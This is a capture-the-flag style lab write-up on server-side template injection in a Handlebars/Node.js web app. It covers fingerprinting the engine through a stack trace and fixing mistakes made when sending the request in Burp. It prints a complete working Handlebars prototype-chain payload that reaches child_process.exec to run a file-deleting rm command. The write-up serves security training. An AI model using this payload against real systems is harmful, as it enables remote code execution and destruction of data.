# Lab 4 — Server-side template injection in an unknown language with a documented exploit

**Level:** Practitioner | **Status:** Solved

## The twist

Same game as Lab 3 — fingerprint the engine, then find an RCE primitive via documentation — but this time the engine is obscure enough that you can't pattern-match it from memory at all. The skill being tested: detect, extract clues, search, and let documentation (not instinct) tell you the exploit.

## The injection point

The shop homepage's `message` query parameter (`?message=Unfortunately this product is out of stock`), reflected directly onto the page — the same general shape of injection point as Lab 1.

## Fingerprinting

1. `?message={{7*7}}` and `?message=${7*7}` both came back as **literal, unescaped text** — neither the Jinja2/Twig-style nor the FreeMarker/Velocity-style family evaluated. Ruling out both common families was itself useful information.
2. Retrying `{{7*7}}` produced a full **Internal Server Error** with a stack trace:
   ```
   /opt/node-v19.8.1-linux-x64/lib/node_modules/handlebars/dist/cjs/handlebars/compiler/parser.js:267
   Error: Parse error on line 1: {{7*7}}
   Expecting 'ID', 'STRING', 'NUMBER', 'BOOLEAN', 'UNDEFINED', 'NULL', 'DATA', got 'INVALID'
   ```
   This confirmed the engine: **Handlebars**, running on Node.js v19.8.1.

Worth understanding *why* it errored instead of evaluating: Handlebars is deliberately "logic-less" — its `{{ }}` syntax only allows identifiers, helper calls, and literals, not arbitrary expressions. `7*7` isn't valid Handlebars syntax at all, so the parser choked — a different failure mode from FreeMarker (Lab 3), which happily evaluates expressions it's given.

## Finding the gadget via documentation

Since Handlebars has no built-in "run arbitrary code" expression, there's no one-liner equivalent to FreeMarker's `?new`. The only way in is a specific, publicly-documented technique that abuses Handlebars' `{{#with}}`/`{{lookup}}` helpers to walk the JavaScript prototype chain and ultimately reach `child_process.exec`:

```
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
```

Mechanism: starting from a plain string (`"s"`), the chain climbs to its `constructor` (the `String` class) via `{{#with}}`/`{{lookup}}`, then abuses `push`/`pop` on arrays to swap a built-in function's source for the malicious one-liner, and `.apply()` runs it.

## Mistakes caught along the way

- **Raw line breaks in the request.** The payload (written multi-line for readability) was pasted directly into Burp Repeater's request line with literal newlines preserved — this breaks HTTP request framing, truncating the request mid-payload and producing confusing partial-parse errors. Fix: strip all line breaks, send it as one single line.
- **Leftover text before the payload.** A stray fragment of a previous (unrelated) value stuck to the front of the parameter (e.g. `wrtz{{#with...`) survived several edits because the old value wasn't fully cleared before pasting the new one.
- **Manual raw-text editing lost part of the payload.** Hand-editing the long single-line request in Burp's Raw tab silently truncated the tail of the payload on one attempt. Switching to Burp's **Request query parameters** panel (Inspector) to set the value directly — rather than hand-splicing raw request text — avoided this, and Burp handled the URL-encoding automatically.

## Exploitation

Delivered as a single-line, fully URL-encoded `message` parameter via Burp Repeater (built through the Inspector's query-parameter editor, not hand-typed raw text), with the command set to `rm /home/carlos/morale.txt`. Deleted the file and solved the lab.

## General lesson

When a lab's engine isn't named and doesn't match any common bracket syntax (`{{ }}`/`${ }` both echo literally rather than evaluate), don't assume the parameter is safe — force an error. A parser stack trace is often the single fastest fingerprinting signal available (it named the library and Node version outright here), far more reliable than guessing from behavior alone.

Also: when a multi-line payload needs to go out as a single HTTP parameter, strip the line breaks before sending — raw newlines break request framing, not just readability. And when manually splicing a long, special-character-heavy payload into a raw request editor keeps going wrong, use the tool's structured parameter editor instead of fighting the raw text by hand.

---

[All SSTI labs](./README.md) · [← Lab 3](./lab-03.md) · [Lab 5 →](./lab-05.md)

